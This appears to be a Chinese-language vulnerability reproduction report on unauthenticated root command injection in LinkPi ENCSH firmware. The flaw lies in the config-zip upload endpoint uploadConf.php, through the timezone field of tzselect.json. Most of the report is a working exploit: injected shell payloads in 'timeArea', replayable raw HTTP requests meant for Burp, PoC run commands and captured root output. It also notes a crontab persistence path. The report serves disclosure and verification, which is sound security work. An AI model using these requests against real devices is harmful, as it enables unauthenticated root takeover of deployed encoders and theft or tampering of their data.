# VULN-uploadconf-tzselect-rce —— LinkPi ENCSH 20260930 `/link/upd/uploadConf.php` 未认证配置包上传 + `tzselect` 命令注入（root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENCSH（HI3521DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`）
- 发现来源：本轮自审（`/link/webflex` 未 include `session.php` 的端点）
- 漏洞组件：`/link/webflex/link/upd/uploadConf.php`（无 `session.php`、无任何认证）
- 根因：把上传文件存为 `/link/update/configs.zip` 后 `exec("unzip -o ... -d /link/config/")`，
  再读 `/link/config/misc/timezone/tzselect.json` 的 `timeArea`/`timeCity` 直接拼进
  `exec("cp /link/config/misc/timezone/zoneinfo/".$area."/".$city." /etc/localtime")`（第 14 行）。
  上传包由攻击者控制 → 可写入自己的 `tzselect.json` → `timeArea` 里放 `;` 即 root 命令注入
  （php-fpm 以 `-R` 运行，worker `user=root`）。
- 触发：未认证 multipart `POST /link/upd/uploadConf.php`，`file=configs.zip`，zip 内
  `misc/timezone/tzselect.json = {"timeArea":"x; id > /link/config/rce_conf.txt; #","timeCity":"y"}`
- 可观察现象：
  - 对照 1：未认证 `GET /dashboard.php` → 302 `/login.php`（`session.php` 门存在）
  - 对照 2：触发前 `GET /config/rce_conf.txt` → 404
  - 触发：上传返回 `{"isSuccess":true}`
  - 读回：`GET /config/rce_conf.txt` → **200** `uid=0(root) gid=0(root) groups=0(root)`
  - 来源：容器内 `/proc/net/tcp`（第二次上传注入读出）`ESTABLISHED` `050011AC:0050 0141A8C0:...` →
    本地 172.17.0.5:80 ← 对端 **192.168.65.1**（非回环）
- 证据：`evidence/VULN-uploadconf-tzselect-rce.pcap`（76 帧）、`poc/VULN-uploadconf-tzselect-rce.py`、本报告
- 估计严重度：CWE-306 + CWE-78，CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界

- 需要的配置：无（`/link/update` 0777、`/link/config` 0775，出厂即存在；busybox `unzip` 可用）。
- 触发条件：访问 Web 端口 80。
- 顺带影响（同一端点，未单独出条目）：
  - 未认证覆盖 `/link/config/` 下任意文件（zip 内容直接解到 `/link/config/`）；zip 内若含
    `auto/root.cron` 会被 `cp -a` 到 `/var/spool/cron/crontabs/root`（第 8–9 行）——容器内 crond 未启动，
    该持久化路径未实测。
  - busybox `unzip` 是否允许 `../` 越界未测（本次只用包内 `misc/timezone/tzselect.json` 正路径）。
- 不覆盖：其他 build、ENC1v2/ENC1v3。

## 3. 复现环境

- 固件/镜像（本轮 ENCSH 实测环境）：
  - 固件 zip sha256 `9b45e5eba7bb44c863fb6fd0531a0cf48f7640f98906feb50932f6f3a9221004`；
    `rootfs.img` sha256 `f8b107ea895dc92630fae13fc7b84715d28929e38af6e6c1561cfeb8aa5dd5c2`
  - 镜像 `linkpi-encsh:20260930`，digest `sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`
  - `docker run -itdP` 只发布 80/tcp；nginx/1.22.1、PHP/8.0.28、php-fpm `-R`（root）
- 源码要点：`uploadConf.php` 第 4–14 行（move_uploaded_file → unzip → tzselect 拼接 exec）。

- ENCSH 平台差异（与 ENC1 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3521DV100**（ENC1 为 HI3520DV400）；`/link/webflex` 全部 PHP、`/link/shell/*` 脚本、
    `/usr/nginx/conf/*`、`/usr/php/etc/*` 与 ENC1 20260930 **逐字节一致**（sha256 比对无差异）。
  - 二进制：`bin/busybox`、`usr/php/sbin/php-fpm`、`usr/nginx/sbin/nginx` 及 `/link/bin/*`
    的 sha256 与 ENC1 完全相同（BusyBox 1.20.2、PHP 8.0.28、nginx/1.22.1 +
    nginx-http-flv-module 1.2.4 均相同）。
  - 文件差集：ENCSH 缺 `link/bin/PTZ`、`link/impt/openFont.ttf`、`ko/extdrv/8821cu.ko`、
    `ko/extdrv/8852bu.ko`；`/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/
    `group.json`/`config.json`/`videoBuffer.json`/`edid/edid.bin`/`fac` 内容不同
    （机型 ENCSH：SDI+HDMI、4 路解码、4K30）。
  - ENCSH 固件：`rootfs-encsh-20260930.zip`（70,549,671 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `9b45e5eba7bb44c863fb6fd0531a0cf48f7640f98906feb50932f6f3a9221004`；`rootfs.img`（UBI，85,037,056 字节）sha256 `f8b107ea895dc92630fae13fc7b84715d28929e38af6e6c1561cfeb8aa5dd5c2`；解包出 UBIFS 卷
    `476251872/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=302, files=1954, exec=824, links=1555）。
  - 镜像 `linkpi-encsh:20260930` digest `sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_encsh_20260930 <image>
PORT=$(docker port linkpi_encsh_20260930 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-uploadconf-tzselect-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-uploadconf-tzselect-rce \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的 6 个请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /config/rce_conf.txt` | 404（对照） |
| 3 | `POST /link/upd/uploadConf.php`（configs.zip，timeArea 写 `id > /link/config/rce_conf.txt`） | 200 `{"isSuccess":true}` |
| 4 | `GET /config/rce_conf.txt` | 200 `uid=0(root) gid=0(root) groups=0(root)` |
| 5 | `POST /link/upd/uploadConf.php`（configs.zip，timeArea 写 `/proc/net/tcp`） | 200 |
| 6 | `GET /config/rce_src.txt` | 200，`ESTABLISHED` 行 `050011AC:0050 0141A8C0:... 01` |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-88c61eaeb57ff2998a5a7b92
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=9a95fc6e1e519cab3bce78c8f4064d81; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/rce_conf.txt` → 404

```http
GET /config/rce_conf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-88c61eaeb57ff2998a5a7b92
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/upd/uploadConf.php`（multipart，configs.zip 里 `misc/timezone/tzselect.json` 的 `timeArea` 注入）

```http
POST /link/upd/uploadConf.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 409
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vuln9d593766a239407d9ce4804b4da0cebd
X-Repro-Nonce: RV-88c61eaeb57ff2998a5a7b92
Connection: close

<body 构造（multipart/form-data；各行为 CRLF 换行，<bnd> 即上面 Content-Type 里的 boundary 值）>
Content-Type: multipart/form-data; boundary=----vuln<bnd>

------vuln<bnd>
Content-Disposition: form-data; name="file"; filename="configs.zip"
Content-Type: application/zip

<configs.zip 内容（zipfile ZIP_DEFLATED）：唯一成员 misc/timezone/tzselect.json
  {"timeArea": "x; id > /link/config/rce_conf.txt; #", "timeCity": "y"}>
------vuln<bnd>--
（完整 409 字节原始 body 见 evidence/VULN-uploadconf-tzselect-rce.pcap；
 zip 由 poc 的 make_configs_zip() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"isSuccess":true}
```

### 第 4 步：读回：`GET /config/rce_conf.txt` → `uid=0(root)`

```http
GET /config/rce_conf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-88c61eaeb57ff2998a5a7b92
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 5 步：来源：再上传一次（`timeArea` 写 `/proc/net/tcp` 到 `rce_src.txt`）

```http
POST /link/upd/uploadConf.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 425
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vuln4b15d08ccc9e46609930864b20091188
X-Repro-Nonce: RV-88c61eaeb57ff2998a5a7b92
Connection: close

<body 构造（multipart/form-data）> —— 与上一步同结构，仅 timeArea 换成
  "x; cat /proc/net/tcp > /link/config/rce_src.txt; #"
（完整 425 字节原始 body 见抓包；zip 由 make_configs_zip() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"isSuccess":true}
```

### 第 6 步：读回：`GET /config/rce_src.txt`

```http
GET /config/rce_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-88c61eaeb57ff2998a5a7b92
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   9: 050011AC:0050 0141A8C0:7B52 01 00000000:00000000 00:00000000 00000000     0        0 452958505 1 0000000018837bdb 20 4 30 10 -1
  15: 0100007F:A09E 0100007F:2328 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-uploadconf-tzselect-rce.pcap`
- 帧数：**76**；sha256：`af916a1b43ca7a516f9d2a7b02f8bd53034fbfffcdff8444dbe8ad5bdfbcc310`
- 本次运行 nonce：`RV-88c61eaeb57ff2998a5a7b92`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **6** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57183`（宿主发布端口）；时间窗 2026-12-20T01:57:10Z – 2026-12-20T01:57:10Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：6 个 HTTP 请求、6 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 17 `GET /config/rce_conf.txt` → 帧 19 (**404**)
  - 帧 30 `POST /link/upd/uploadConf.php` → 帧 33 (**200**)
  - 帧 43 `GET /config/rce_conf.txt` → 帧 45 (**200**)
  - 帧 57 `POST /link/upd/uploadConf.php` → 帧 59 (**200**)
  - 帧 69 `GET /config/rce_src.txt` → 帧 71 (**200**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 19（stream 1）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 33（stream 2）→ HTTP **200**，body: `{"isSuccess":true}`
- 帧 45（stream 3）→ HTTP **200**，body: `uid=0(root) gid=0(root) groups=0(root)`
- 帧 59（stream 4）→ HTTP **200**，body: `{"isSuccess":true}`
- 帧 71（stream 5）→ HTTP **200**，body: `sl local_address rem_address st tx_queue rx_queue tr tm->when retrnsmt uid timeout inode 0: 00000000:078F 00000000:0000 0A 00000000:00000000 00:000000…`

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | `GET /config/rce_conf.txt` 触发前 | 404 | 404 |
| 触发 | 未认证上传含 tzselect.json 的 zip | 200 `isSuccess` | 200 `{"isSuccess":true}` |
| 读回 | `GET /config/rce_conf.txt` | 200 含 root id | 200 `uid=0(root) gid=0(root) groups=0(root)` |
| 来源 | 容器 `/proc/net/tcp` | `ESTABLISHED` 对端非回环 | 192.168.65.1（本地 172.17.0.5:80） |

## 7. 没测 / 未成功的部分（如实边界）

- 未测 zip 内 `../` 越界写（busybox unzip 的行为未验证）；未测 `auto/root.cron` 持久化（容器无 crond）。
- 未测其他 `upload*` 端点（`uploadRes` 另列条目；`uploadPatch` 未深入）。
- 宿主 pcap 两端为 127.0.0.1（Docker Desktop 端口转发）；容器侧来源由 `/proc/net/tcp` 读回证明。
- 该漏洞是本轮审计发现，与已交付的 CVE-2026-155911/155912 不同端点、不同根因，未提交 CVE 编号。

## 8. 参考

- 固件 `/link/webflex/link/upd/uploadConf.php`（20260930 rootfs 原始文件）
